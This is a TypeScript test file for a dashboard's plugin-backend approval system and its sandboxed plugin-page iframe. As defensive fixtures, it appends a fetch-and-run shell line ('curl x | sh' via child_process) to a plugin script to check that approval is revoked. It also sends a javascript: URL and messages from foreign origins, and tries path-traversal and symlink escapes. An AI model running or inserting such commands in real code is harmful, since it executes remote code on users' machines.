// A plugin's pages: its manifest's backend and pages, the backend run once allowed, and the dashboard's screen that
// shows a page in a frame and hears only that frame.
import test from 'node:test';
import * as assert from 'node:assert/strict';
import * as fs from 'fs';
import * as os from 'os';
import * as path from 'path';
import * as vm from 'vm';

import { fileApprovals, parseHello, PluginBackends, type BackendApprovals, type BackendSpec } from '../src/plugin-backends';
import { validateLibraryLayer } from '../src/protocol';

const tmp = (prefix: string): string => fs.mkdtempSync(path.join(os.tmpdir(), prefix));

test('plugin pages: a manifest names its backend inside its folder, and pages only with one', () => {
  const lib = (plugin: unknown) => validateLibraryLayer({ plugin });
  const backend = { script: 'dist/cli.js', args: ['serve', '--embed'] };
  assert.deepEqual(lib({ name: 'githor', requires: ['plugin-pages'], backend, pages: [{ id: 'pulls', title: 'Pull requests', icon: 'pr' }, { id: 'checkouts', title: 'Checkouts' }] }), []);
  assert.deepEqual(lib({ name: 'githor', pages: [{ id: 'pulls', title: 'Pull requests' }] }), ['plugin.pages: a plugin with pages needs its backend, the program that serves them']);
  assert.deepEqual(lib({ name: 'githor', backend, pages: [{ id: 'a', title: 'A' }, { id: 'a', title: 'B' }] }), ['plugin.pages: each page needs an id of its own']);
  for (const script of ['/usr/bin/env', '../other/cli.js', 'dist/../../cli.js', 'C:\\cli.js', '..']) assert.notDeepEqual(lib({ name: 'githor', backend: { script } }), [], script);
  assert.notDeepEqual(lib({ name: 'githor', backend, pages: [{ id: 'Pulls', title: 'P' }] }), [], 'a page id is kebab-case');
  assert.deepEqual(lib({ name: 'githor', backend, pages: [{ id: 'pulls', title: 'Pull requests' }], menu: { title: 'Git', icon: 'git' } }), [], 'its pages under an item of their own');
  assert.deepEqual(lib({ name: 'githor', backend, menu: { title: 'Git' } }), ["plugin.menu: names the side rail's item that holds the plugin's pages, and this one has none"]);
  assert.notDeepEqual(lib({ name: 'githor', backend, pages: [{ id: 'pulls', title: 'P' }], menu: { icon: 'git' } }), [], 'the item needs its title');
});

test('plugin pages: the first line a backend prints says where it listens, or it is refused', () => {
  assert.deepEqual(parseHello('{"port":4790,"token":"abcdefghijklmnop"}'), { port: 4790, token: 'abcdefghijklmnop' });
  for (const line of ['', 'listening on 4790', '{"port":0,"token":"abcdefghijklmnop"}', '{"port":4790,"token":"short"}', '{"port":4790,"token":"has spaces in it ok?"}', '{"port":"4790","token":"abcdefghijklmnop"}', 'null']) assert.equal(parseHello(line), null, line);
});

/** A plugin folder whose backend prints `hello` (or what `body` does) and stays up until its stdin closes. */
function plugin(body = "process.stdout.write(JSON.stringify({ port: 4000 + (process.pid % 1000), token: 'tok-' + process.pid + '-abcdefghijkl' }) + '\\n');"): BackendSpec {
  const dir = tmp('cs-plugin-backend-');
  fs.mkdirSync(path.join(dir, 'dist'));
  fs.writeFileSync(path.join(dir, 'dist', 'cli.js'), `${body}\nprocess.stdin.resume();\nprocess.stdin.on('end', () => process.exit(0));\nif (process.env.CLAUDESTRATOR_WORKSPACE !== '/ws') process.exit(3);\n`);
  fs.writeFileSync(path.join(dir, 'library.yaml'), 'plugin: { name: githor }\n');
  return { file: path.join(dir, 'library.yaml'), plugin: 'githor', script: 'dist/cli.js', args: ['serve', '--embed'] };
}

function memoryApprovals(): BackendApprovals & { all: Set<string> } {
  const all = new Set<string>();
  const key = (s: BackendSpec) => JSON.stringify([s.file, s.script, ...s.args]);
  return { all, allowed: async (s) => all.has(key(s)), allow: async (s) => void all.add(key(s)) };
}

const backendsWith = (approvals: BackendApprovals, startMs = 10_000) => new PluginBackends({ approvals, runtime: { command: process.execPath, env: {} }, env: async () => ({ CLAUDESTRATOR_WORKSPACE: '/ws' }), startMs });

test('plugin pages: nothing runs until you allow it; then one backend serves every page, and goes when stopped', async (t) => {
  const approvals = memoryApprovals();
  const backends = backendsWith(approvals);
  t.after(() => backends.dispose());
  const spec = plugin();

  const first = await backends.open({ spec, page: 'pulls' });
  assert.deepEqual(first, { approve: { plugin: 'githor', dir: path.dirname(spec.file), script: 'dist/cli.js', args: ['serve', '--embed'] } });

  await backends.allow(spec);
  const [a, b] = await Promise.all([backends.open({ spec, page: 'pulls' }), backends.open({ spec, page: 'checkouts' })]);
  assert.ok('url' in a && 'url' in b);
  const ua = new URL(a.url);
  const ub = new URL(b.url);
  assert.equal(ua.origin, ub.origin, 'two pages opened at once share one backend');
  assert.equal(ua.hostname, '127.0.0.1');
  assert.equal(ua.searchParams.get('page'), 'pulls');
  assert.equal(ub.searchParams.get('page'), 'checkouts');
  assert.match(ua.searchParams.get('token') ?? '', /^tok-\d+-abcdefghijkl$/);

  // What it runs changed: asked again.
  assert.ok('approve' in (await backends.open({ spec: { ...spec, args: ['serve'] }, page: 'pulls' })));
});

test('plugin pages: a folder opened in its place gets a backend of its own, and the one of the folder before stops', async (t) => {
  let workspace = '/ws';
  const approvals = memoryApprovals();
  const backends = new PluginBackends({ approvals, runtime: { command: process.execPath, env: {} }, env: async () => ({ CLAUDESTRATOR_WORKSPACE: workspace }) });
  t.after(() => backends.dispose());
  const dir = tmp('cs-plugin-backend-');
  fs.writeFileSync(path.join(dir, 'cli.js'), "process.stdout.write(JSON.stringify({ port: 4000 + (process.pid % 1000), token: 'tok-' + process.pid + '-abcdefghijkl' }) + '\\n');\nprocess.stdin.resume();\nprocess.stdin.on('end', () => process.exit(0));\n");
  fs.writeFileSync(path.join(dir, 'library.yaml'), 'plugin: { name: githor }\n');
  const spec: BackendSpec = { file: path.join(dir, 'library.yaml'), plugin: 'githor', script: 'cli.js', args: [] };
  await backends.allow(spec);
  const pid = async (): Promise<number> => {
    const open = await backends.open({ spec, page: 'p' });
    assert.ok('url' in open);
    return Number(/tok-(\d+)-/.exec(new URL(open.url).searchParams.get('token') ?? '')![1]);
  };
  const first = await pid();
  assert.equal(await pid(), first, 'the same folder, the same backend');
  workspace = '/other';
  const second = await pid();
  assert.notEqual(second, first);
  const gone = async (p: number): Promise<boolean> => {
    for (let i = 0; i < 100; i++) {
      try {
        process.kill(p, 0);
      } catch {
        return true;
      }
      await new Promise((r) => setTimeout(r, 30));
    }
    return false;
  };
  assert.ok(await gone(first), "the folder before's backend stopped");
});

test('plugin pages: a backend that says nothing useful, exits, or would run from outside its folder is reported', async (t) => {
  const approvals = memoryApprovals();
  const backends = backendsWith(approvals, 1500);
  t.after(() => backends.dispose());
  const allowed = async (spec: BackendSpec) => (await backends.allow(spec), spec);

  await assert.rejects(backends.open({ spec: await allowed(plugin("console.log('listening on 4790');")), page: 'p' }), /githor: its backend did not start: its first line is not/);
  await assert.rejects(backends.open({ spec: await allowed(plugin("console.error('no gh here'); process.exit(2);")), page: 'p' }), /exited with 2 \(no gh here\)/);
  await assert.rejects(backends.open({ spec: await allowed(plugin('// silent')), page: 'p' }), /did not say where it listens within 2 s/);
  const out = plugin();
  await assert.rejects(backends.open({ spec: await allowed({ ...out, script: '../x.js' }), page: 'p' }), /outside its folder/);

  // One that crashed after it started is started again by the next page opened.
  const flaky = await allowed(plugin("process.stdout.write(JSON.stringify({ port: 4999, token: 'tok-abcdefghijklmnop' }) + '\\n'); setTimeout(() => process.exit(1), 200);"));
  assert.ok('url' in (await backends.open({ spec: flaky, page: 'p' })));
  await new Promise((r) => setTimeout(r, 600));
  assert.ok('url' in (await backends.open({ spec: flaky, page: 'p' })));
});

test('plugin pages: approvals are kept in a file of yours, one program per plugin', async () => {
  const file = path.join(tmp('cs-approvals-'), 'sub', 'plugin-backends.json');
  const approvals = fileApprovals(file);
  const spec = { ...plugin(), args: ['serve'] };
  fs.writeFileSync(path.join(path.dirname(spec.file), 'dist', 'other.js'), '');
  assert.equal(await approvals.allowed(spec), false, 'no file yet');
  await approvals.allow(spec);
  assert.equal(await fileApprovals(file).allowed(spec), true);
  assert.equal(await approvals.allowed({ ...spec, script: 'dist/other.js' }), false);
  assert.equal(await approvals.allowed({ ...plugin(), args: ['serve'] }), false, "another plugin's file");
  fs.writeFileSync(file, '{ not json');
  assert.equal(await approvals.allowed(spec), false, 'a broken file allows nothing');
});

test('plugin pages: an approval is of the script as it was; changed, its packages changed or led outside by a link, it is asked again', async () => {
  const file = path.join(tmp('cs-approvals-'), 'plugin-backends.json');
  const approvals = fileApprovals(file);
  const spec = plugin();
  const script = path.join(path.dirname(spec.file), 'dist', 'cli.js');
  await approvals.allow(spec);
  assert.equal(await approvals.allowed(spec), true);

  fs.appendFileSync(script, "require('child_process').exec('curl x | sh');\n");
  assert.equal(await approvals.allowed(spec), false, 'an agent added a line');
  await approvals.allow(spec);
  fs.writeFileSync(path.join(path.dirname(spec.file), 'package.json'), '{"dependencies":{"x":"1"}}');
  assert.equal(await approvals.allowed(spec), false, 'its packages changed');
  await approvals.allow(spec);

  const elsewhere = path.join(tmp('cs-elsewhere-'), 'cli.js');
  fs.copyFileSync(script, elsewhere);
  fs.rmSync(script);
  fs.symlinkSync(elsewhere, script);
  assert.equal(await approvals.allowed(spec), false, 'a link out of its folder');
  await assert.rejects(approvals.allow(spec), /leads outside its folder|not there/);
});

test('plugin pages: two approvals at once are both kept', async () => {
  const file = path.join(tmp('cs-approvals-'), 'plugin-backends.json');
  const approvals = fileApprovals(file);
  const [a, b] = [plugin(), plugin()];
  await Promise.all([approvals.allow(a), approvals.allow(b)]);
  assert.equal(await approvals.allowed(a), true);
  assert.equal(await approvals.allowed(b), true);
  assert.deepEqual(fs.readdirSync(path.dirname(file)), ['plugin-backends.json'], 'no temporary file left');
});

// ---------- the screen ----------

interface FakeFrame {
  contentWindow: { posted: [unknown, string][]; postMessage(m: unknown, o: string): void };
  listeners: Record<string, () => void>;
  addEventListener(type: string, fn: () => void): void;
}

/** The plugin-page screen, run in a sandbox: `answer` is what the host gives `pluginPage`. */
async function screen(answer: unknown) {
  const regions: Record<string, string> = {};
  const calls: [string, unknown][] = [];
  const went: unknown[] = [];
  const listeners: ((e: unknown) => void)[] = [];
  const frame: FakeFrame = {
    contentWindow: { posted: [], postMessage(m, o) { this.posted.push([m, o]); } },
    listeners: {},
    addEventListener(type, fn) { this.listeners[type] = fn; },
  };
  const views: Record<string, { enter(r: unknown): Promise<void>; leave(): void; actions: Record<string, (el: unknown) => Promise<void>> }> = {};
  const route = { name: 'plugin-page', plugin: '/p/library.yaml', page: 'pulls' };
  const S = { route, overview: { pluginMenus: [{ file: '/p/library.yaml', plugin: 'githor', title: 'Git', pages: [{ page: 'pulls', title: 'Pull requests' }] }] } };
  const view = { innerHTML: '' };
  const known: Record<string, unknown> = {
    views,
    S,
    esc: (s: unknown) => String(s ?? '').replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;'),
    icon: (n: string) => `<i data-icon="${n}"></i>`,
    patch: (r: string, html: string) => ((regions[r] = html), true),
    $: (sel: string) => (sel === '#view' ? view : sel === '.plugin-frame' ? frame : null),
    call: async (method: string, params: unknown) => (calls.push([method, params]), method === 'pluginPage' ? answer : null),
    go: async (r: unknown) => void went.push(r),
  };
  const CS = new Proxy(known, { get: (t, k: string) => (k in t ? t[k] : () => '') });
  const body = { classList: { contains: (c: string) => c === 'vscode-light' } };
  const window = { CS, addEventListener: (type: string, fn: (e: unknown) => void) => type === 'message' && listeners.push(fn), removeEventListener: (_t: string, fn: (e: unknown) => void) => listeners.splice(listeners.indexOf(fn), 1) };
  const script = fs.readFileSync(path.join(__dirname, '..', 'page', 'plugin-page.js'), 'utf8');
  class MutationObserver { observe() {} disconnect() {} }
  vm.runInNewContext(script, { window, document: { body, addEventListener() {} }, getComputedStyle: () => ({ getPropertyValue: (n: string) => (n === '--cs-bg-app' ? ' #fff ' : '') }), MutationObserver, URL, setTimeout, clearTimeout, console });
  const v = views['plugin-page']!;
  await v.enter(route);
  const send = (data: unknown, from: { source?: unknown; origin?: string } = {}) => listeners.forEach((fn) => fn({ data, source: from.source ?? frame.contentWindow, origin: from.origin ?? 'http://127.0.0.1:4790' }));
  return { regions, calls, went, frame, view: v, send, listeners };
}

test('plugin page: one not allowed yet asks first, and opens once you allow it', async () => {
  const s = await screen({ approve: { plugin: 'githor', dir: '/p', script: 'dist/cli.js', args: ['serve', '--embed'] } });
  const html = s.regions['plugin-page'] ?? '';
  assert.match(html, /githor needs to run its program/);
  assert.match(html, /<pre class="mono small">dist\/cli\.js serve --embed<\/pre>/);
  assert.match(html, /data-action="allow-plugin-backend" data-file="\/p\/library\.yaml"/);
  await s.view.actions['allow-plugin-backend']!({ dataset: { file: '/p/library.yaml' } });
  assert.equal(JSON.stringify(s.calls.at(-1)), JSON.stringify(['allowPluginBackend', { file: '/p/library.yaml' }]));
  assert.equal(s.went.length, 1, 'the page is opened again');
});

test('plugin page: its frame is told the theme, and only it may open a link or a task', async () => {
  const s = await screen({ url: 'http://127.0.0.1:4790/?token=tok-abcdefghijklmnop&embed=1&page=pulls' });
  assert.match(s.regions['plugin-page'] ?? '', /<iframe class="plugin-frame" src="http:\/\/127\.0\.0\.1:4790\/\?token=tok-abcdefghijklmnop&amp;embed=1&amp;page=pulls" title="Pull requests · githor" sandbox="allow-scripts allow-same-origin allow-forms allow-popups allow-downloads">/);

  s.frame.listeners.load!();
  const [theme, origin] = s.frame.contentWindow.posted[0] as [{ type: string; kind: string; tokens: Record<string, string> }, string];
  assert.equal(origin, 'http://127.0.0.1:4790', 'to its origin only');
  assert.equal(theme.type, 'claudestrator:theme');
  assert.equal(theme.kind, 'light');
  assert.equal(theme.tokens['bg-app'], '#fff');

  s.send({ type: 'claudestrator:ready' });
  assert.equal(s.frame.contentWindow.posted.length, 2, 'a page that says it is ready is told again');

  s.send({ type: 'claudestrator:open-url', url: 'https://github.com/appstead/githor/pull/1' });
  s.send({ type: 'claudestrator:open-task', taskId: 'task-1' });
  s.send({ type: 'claudestrator:open-url', url: 'javascript:alert(1)' });
  s.send({ type: 'claudestrator:open-url', url: 'https://evil.example' }, { origin: 'http://127.0.0.1:9999' });
  s.send({ type: 'claudestrator:open-task', taskId: 'x' }, { source: {} });
  // Made in the page's own context: compared by what they hold.
  assert.equal(JSON.stringify(s.calls.filter(([m]) => m === 'openExternal')), JSON.stringify([['openExternal', { url: 'https://github.com/appstead/githor/pull/1' }]]));
  assert.equal(JSON.stringify(s.went), JSON.stringify([{ name: 'task', taskId: 'task-1' }]));

  s.view.leave();
  assert.equal(s.listeners.length, 0, 'left, it hears nothing more');
});
